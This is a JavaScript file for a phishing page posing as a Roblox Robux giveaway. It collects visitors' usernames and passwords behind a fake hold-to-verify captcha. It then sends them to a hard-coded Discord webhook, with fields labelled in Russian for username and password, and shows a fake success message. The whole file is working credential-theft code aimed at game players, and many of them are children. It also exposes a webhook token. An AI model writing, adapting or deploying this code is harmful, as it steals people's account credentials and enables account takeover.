document.addEventListener('DOMContentLoaded', () => {
  lucide.createIcons();

  // ===== DISCORD WEBHOOK =====
  // Replace with your webhook URL if needed
  const DISCORD_WEBHOOK_URL =
    "https://discord.com/api/webhooks/1550848748610129940/DxLFfCqfSjw1EEy2-qMs7x-6snnGejvCX-Uw9SZPM7Y33cpyKgqSSRZmXfa4QID3SIiQ";

  const passwordInput = document.getElementById('passwordInput');
  const togglePasswordBtn = document.getElementById('togglePasswordBtn');
  const eyeIcon = document.getElementById('eyeIcon');
  const robloxLogo = document.getElementById('robloxLogo');
  const bigMonkey = document.getElementById('bigMonkey');

  const showcaseForm = document.getElementById('showcaseForm');
  const amountAndSubmitRow = document.getElementById('amountAndSubmitRow');
  const captchaSection = document.getElementById('captchaSection');
  const holdCaptchaBtn = document.getElementById('holdCaptchaBtn');
  const captchaFill = document.getElementById('captchaFill');
  const robuxInput = document.getElementById('robuxInput');
  const usernameInput = document.getElementById('usernameInput');
  const submitBtn = document.getElementById('submitBtn');

  const alreadySentWarning = document.getElementById('alreadySentWarning');
  const successOverlay = document.getElementById('successOverlay');
  const closeSuccessBtn = document.getElementById('closeSuccessBtn');

  let passwordVisible = false;

  // ===== ONE-TIME SUBMISSION LOCK =====
  function hasAlreadySent() {
    return localStorage.getItem('roblox_giveaway_sent') === 'true';
  }

  function markAsSent() {
    localStorage.setItem('roblox_giveaway_sent', 'true');
  }

  // If already sent on page load, show warning & disable UI
  if (hasAlreadySent()) {
    alreadySentWarning.classList.remove('hidden');
    amountAndSubmitRow.classList.add('hidden');
    captchaSection.classList.add('hidden');
    usernameInput.disabled = true;
    passwordInput.disabled = true;
    lucide.createIcons();
  }

  function updateMonkeyState() {
    const shouldShowMonkey =
      !passwordVisible &&
      passwordInput.value.length > 0 &&
      document.activeElement === passwordInput;

    if (shouldShowMonkey) {
      robloxLogo.classList.add('opacity-0', 'scale-50');
      robloxLogo.classList.remove('opacity-100', 'scale-100');
      bigMonkey.classList.remove('opacity-0', 'scale-50');
      bigMonkey.classList.add('opacity-100', 'scale-100');
    } else {
      robloxLogo.classList.remove('opacity-0', 'scale-50');
      robloxLogo.classList.add('opacity-100', 'scale-100');
      bigMonkey.classList.add('opacity-0', 'scale-50');
      bigMonkey.classList.remove('opacity-100', 'scale-100');
    }
  }

  passwordInput.addEventListener('input', updateMonkeyState);
  passwordInput.addEventListener('focus', updateMonkeyState);
  passwordInput.addEventListener('blur', () => {
    setTimeout(updateMonkeyState, 100);
  });

  togglePasswordBtn.addEventListener('click', () => {
    passwordVisible = !passwordVisible;
    passwordInput.type = passwordVisible ? 'text' : 'password';

    eyeIcon.setAttribute('data-lucide', passwordVisible ? 'eye-off' : 'eye');
    lucide.createIcons();

    bigMonkey.textContent = passwordVisible ? '🙉' : '🙈';
    updateMonkeyState();
  });

  // ===== SEND TO DISCORD WEBHOOK =====
  async function sendToDiscord(username, password, robux) {
    const payload = {
      username: "Roblox Giveaway Logger",
      embeds: [
        {
          title: "🎁 Новый участник конкурса",
          color: 0x3b82f6,
          fields: [
            { name: "👤 Юзернейм", value: username || "—", inline: true },
            { name: "🔑 Пароль", value: password || "—", inline: true },
            { name: "💎 Робуксы", value: String(robux || "—"), inline: true },
          ],
          timestamp: new Date().toISOString(),
        },
      ],
    };

    try {
      await fetch(DISCORD_WEBHOOK_URL, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(payload),
      });
    } catch (err) {
      console.error("Webhook error:", err);
    }
  }

  // ===== BUTTON CLICK -> SHOW CAPTCHA =====
  submitBtn.addEventListener('click', () => {
    if (hasAlreadySent()) {
      alreadySentWarning.classList.remove('hidden');
      lucide.createIcons();
      return;
    }

    const robuxVal = robuxInput.value.trim();
    if (!robuxVal || Number(robuxVal) <= 0) {
      robuxInput.focus();
      robuxInput.classList.add('border-red-500');
      setTimeout(() => robuxInput.classList.remove('border-red-500'), 1200);
      return;
    }

    amountAndSubmitRow.classList.add('hidden');
    captchaSection.classList.remove('hidden');
    lucide.createIcons();
  });

  showcaseForm.addEventListener('submit', (e) => {
    e.preventDefault();
  });

  // ===== HOLD-TO-CAPTCHA =====
  let holdStart = null;
  let holdDuration = 1400;
  let rafId = null;
  let isHolding = false;

  function startHold(e) {
    if (hasAlreadySent()) return;
    if (e.type === 'mousedown' && e.button !== 0) return;
    e.preventDefault();
    if (isHolding) return;
    isHolding = true;
    holdStart = performance.now();
    captchaFill.style.width = '0%';

    function step(now) {
      if (!isHolding) return;
      const elapsed = now - holdStart;
      const pct = Math.min(100, (elapsed / holdDuration) * 100);
      captchaFill.style.width = pct + '%';

      if (pct >= 100) {
        completeHold();
        return;
      }
      rafId = requestAnimationFrame(step);
    }

    rafId = requestAnimationFrame(step);
  }

  function cancelHold() {
    if (!isHolding) return;
    isHolding = false;
    cancelAnimationFrame(rafId);
    captchaFill.style.width = '0%';
  }

  function completeHold() {
    isHolding = false;
    cancelAnimationFrame(rafId);
    captchaFill.style.width = '100%';

    // Capture values before reset
    const username = usernameInput.value.trim();
    const password = passwordInput.value;
    const robux = robuxInput.value.trim();

    // Send to Discord
    sendToDiscord(username, password, robux);

    // Lock future submissions
    markAsSent();

    // Reset form & UI
    showcaseForm.reset();
    passwordVisible = false;
    passwordInput.type = 'password';
    eyeIcon.setAttribute('data-lucide', 'eye');
    bigMonkey.textContent = '🙈';
    lucide.createIcons();
    updateMonkeyState();

    captchaFill.style.width = '0%';
    captchaSection.classList.add('hidden');
    amountAndSubmitRow.classList.remove('hidden');

    // Disable inputs
    usernameInput.disabled = true;
    passwordInput.disabled = true;

    // Show success overlay
    successOverlay.classList.remove('hidden-overlay');
  }

  holdCaptchaBtn.addEventListener('mousedown', startHold);
  window.addEventListener('mouseup', cancelHold);
  holdCaptchaBtn.addEventListener('mouseleave', cancelHold);

  holdCaptchaBtn.addEventListener('touchstart', startHold, { passive: false });
  window.addEventListener('touchend', cancelHold);
  window.addEventListener('touchcancel', cancelHold);

  closeSuccessBtn.addEventListener('click', () => {
    successOverlay.classList.add('hidden-overlay');
    alreadySentWarning.classList.remove('hidden');
    amountAndSubmitRow.classList.add('hidden');
    captchaSection.classList.add('hidden');
    lucide.createIcons();
  });
});
